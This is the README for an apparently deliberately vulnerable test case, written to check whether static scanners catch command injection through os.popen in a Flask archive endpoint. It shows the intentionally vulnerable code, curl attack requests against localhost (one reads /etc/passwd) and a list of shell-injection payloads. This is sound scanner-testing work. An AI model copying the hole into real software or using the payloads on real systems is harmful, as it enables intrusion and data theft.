# Command Injection Test Case 03 - os.popen Basic (Length Check Only)

## 漏洞描述
本测试用例展示了使用 `os.popen()` 的命令注入漏洞。应用程序将用户输入直接拼接到 tar 归档命令中，仅做长度检查，没有内容验证。

## 架构
- **入口点**: `app.py` - Flask API端点
- **控制器**: `routes/archive.py` - 处理归档操作
- **服务层**: `services/archive.py` - 执行系统命令 **(SINK点)**
- **模型层**: `models/archive_log.py` - 操作日志
- **工具类**: `utils/input_validator.py` - 输入验证（仅长度检查）

## 数据流
```
HTTP Request (directory_name parameter)
    ↓
app.py:archive_directory() [SOURCE]
    ↓
ArchiveController.create_archive() [PROPAGATION - 仅长度检查]
    ↓
ArchiveService.compress_directory() [SINK - COMMAND INJECTION]
    ↓
os.popen(f"tar -czf {output} {directory_name}") [OS COMMAND EXECUTION]
```

## 漏洞点

### os.popen 命令注入 (`services/archive.py:19-30`)

**端点**: `POST /api/files/archive`

**漏洞代码**:
```python
command = f"tar -czf {output_name} {directory_name}"

# VULNERABILITY: os.popen executes command through shell
pipe = os.popen(command)
output = pipe.read()
```

**问题**:
- 直接将用户输入的 `directory_name` 拼接到 shell 命令中
- `os.popen()` 通过 shell 解析执行命令
- 仅有长度检查（`len > 200`），无内容验证
- 攻击者可注入任意 shell 命令

## 攻击示例

```bash
# 命令链接 - 使用分号
curl -X POST http://localhost:5008/api/files/archive \
  -H "Content-Type: application/json" \
  -d '{"directory_name": "/tmp/data; whoami", "output_name": "out.tar.gz"}'

# 命令链接 - 使用&&
curl -X POST http://localhost:5008/api/files/archive \
  -H "Content-Type: application/json" \
  -d '{"directory_name": "/tmp/data && cat /etc/passwd", "output_name": "out.tar.gz"}'

# 管道命令
curl -X POST http://localhost:5008/api/files/archive \
  -H "Content-Type: application/json" \
  -d '{"directory_name": "/tmp/data | id", "output_name": "out.tar.gz"}'

# 命令替换 - $()
curl -X POST http://localhost:5008/api/files/archive \
  -H "Content-Type: application/json" \
  -d '{"directory_name": "/tmp/data $(whoami)", "output_name": "out.tar.gz"}'
```

## 常见 Payload

```bash
# 命令链接
; whoami
&& whoami
| whoami
|| whoami

# 命令替换
$(id)
`id`

# 换行符
%0a whoami
```

## 测试方法
```bash
# 测试1: 验证正常功能
curl -X POST http://localhost:5008/api/files/archive \
  -H "Content-Type: application/json" \
  -d '{"directory_name": "/tmp/testdir", "output_name": "test.tar.gz"}'

# 测试2: 基础命令注入
curl -X POST http://localhost:5008/api/files/archive \
  -H "Content-Type: application/json" \
  -d '{"directory_name": "/tmp/data; id", "output_name": "out.tar.gz"}'

# 测试3: 命令链接
curl -X POST http://localhost:5008/api/files/archive \
  -H "Content-Type: application/json" \
  -d '{"directory_name": "/tmp/data && echo INJECTED", "output_name": "out.tar.gz"}'
```

## 预期检测
静态扫描工具应该检测到:
- 使用 `os.popen()` 执行 shell 命令
- 用户输入通过字符串格式化拼接到命令中
- 仅有长度检查，缺乏内容验证
- 未使用参数化或命令数组方式
